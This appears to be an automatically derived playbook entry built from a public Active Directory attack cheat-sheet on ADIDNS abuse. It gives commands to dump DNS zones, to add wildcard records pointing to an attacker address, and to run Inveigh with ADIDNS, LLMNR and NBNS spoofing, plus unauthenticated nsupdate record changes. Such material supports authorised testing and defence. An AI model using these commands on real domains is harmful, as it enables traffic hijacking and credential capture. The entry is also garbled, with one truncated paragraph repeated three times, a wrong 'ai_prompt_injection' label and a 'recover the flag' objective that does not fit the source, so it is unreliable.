# Active Directory - Integrated DNS - ADIDNS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0023C28BC0296EC2`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/ad-integrated-dns.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-integrated-dns.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Enumerate all records adidnsdump -u DOMAIN\\user --print-zones dc.domain.corp (--dns-tcp) or bloodyAD --host {target_ip} -d example.lab -u username -p pass123 get dnsDump Query a node dnstool.py -u 'DOMAIN\user' -p 'password' --record '*' --action query $DomainController (--legacy) or bloodyAD -u john.doe -p 'Password123!' --host {target_ip} -d bloody.lab get search --base 'DC=DomainDnsZones,DC=bloody,DC=lab' --filter '(&(name=allmightyDC)(objectClass=dnsNode))' --attr dnsRecord Add a node and attach a record dnstool.py -u 'DOMAIN\user' -p 'password' --record '*' --action add --data $AttackerIP $DomainController or bloodyAD --host {target_ip} -d example.lab -u username -p pass123 add dnsRe

## Concept

Enumerate all records adidnsdump -u DOMAIN\\user --print-zones dc.domain.corp (--dns-tcp) or bloodyAD --host {target_ip} -d example.lab -u username -p pass123 get dnsDump Query a node dnstool.py -u 'DOMAIN\user' -p 'password' --record '*' --action query $DomainController (--legacy) or bloodyAD -u john.doe -p 'Password123!' --host {target_ip} -d bloody.lab get search --base 'DC=DomainDnsZones,DC=bloody,DC=lab' --filter '(&(name=allmightyDC)(objectClass=dnsNode))' --attr dnsRecord Add a node and attach a record dnstool.py -u 'DOMAIN\user' -p 'password' --record '*' --action add --data $AttackerIP $DomainController or bloodyAD --host {target_ip} -d example.lab -u username -p pass123 add dnsRe

## Objective

Reproduce the documented solution for Active Directory - Integrated DNS - ADIDNS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- LDAP-Based (Require authentication)
- Dynamic Updates (Doesn't require authentication)
- DNS Reconnaissance

## Tools

john

## Phases

### analysis: LDAP-Based (Require authentication)

Enumerate all records adidnsdump -u DOMAIN\\user --print-zones dc.domain.corp (--dns-tcp) or bloodyAD --host {target_ip} -d example.lab -u username -p pass123 get dnsDump Query a node dnstool.py -u 'DOMAIN\user' -p 'password' --record '*' --action query $DomainController (--legacy) or bloodyAD -u john.doe -p 'Password123!' --host {target_ip} -d bloody.lab get search --base 'DC=DomainDnsZones,DC=bloody,DC=lab' --filter '(&(name=allmightyDC)(objectClass=dnsNode))' --attr dnsRecord Add a node and

```bash
Invoke-Inveigh -ConsoleOutput Y -ADIDNS combo,ns,wildcard -ADIDNSThreshold 3 -LLMNR Y -NBNS Y -mDNS Y -Challenge 1122334455667788 -MachineAccounts Y
```

### analysis: Dynamic Updates (Doesn't require authentication)

Dynamic DNS (RFC 2136) allows using the DNS protocol to update DNS records: 1. If the zone is set to Secure Only, you need a valid Kerberos ticket. 2. If the zone is set to Nonsecure and Secure, anyone on the network can send updates. Update a record:

```bash
# Linux
cat  dnsupdate.txt
server dc.domain.corp
zone domain.corp
update delete test.domain.corp A
update add test.domain.corp 3600 A {target_ip}
send
EOF

nsupdate dnsupdate.txt

# Windows
Invoke-DNSupdate -DNSType A -DNSName test -DNSData {target_ip} -Verbose
```

### recon: DNS Reconnaissance

Perform ADIDNS searches

```bash
StandIn.exe --dns --limit 20
StandIn.exe --dns --filter SQL --limit 10
StandIn.exe --dns --forest --domain  --user  --pass 
StandIn.exe --dns --legacy --domain  --user  --pass
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/ad-integrated-dns.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-integrated-dns.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
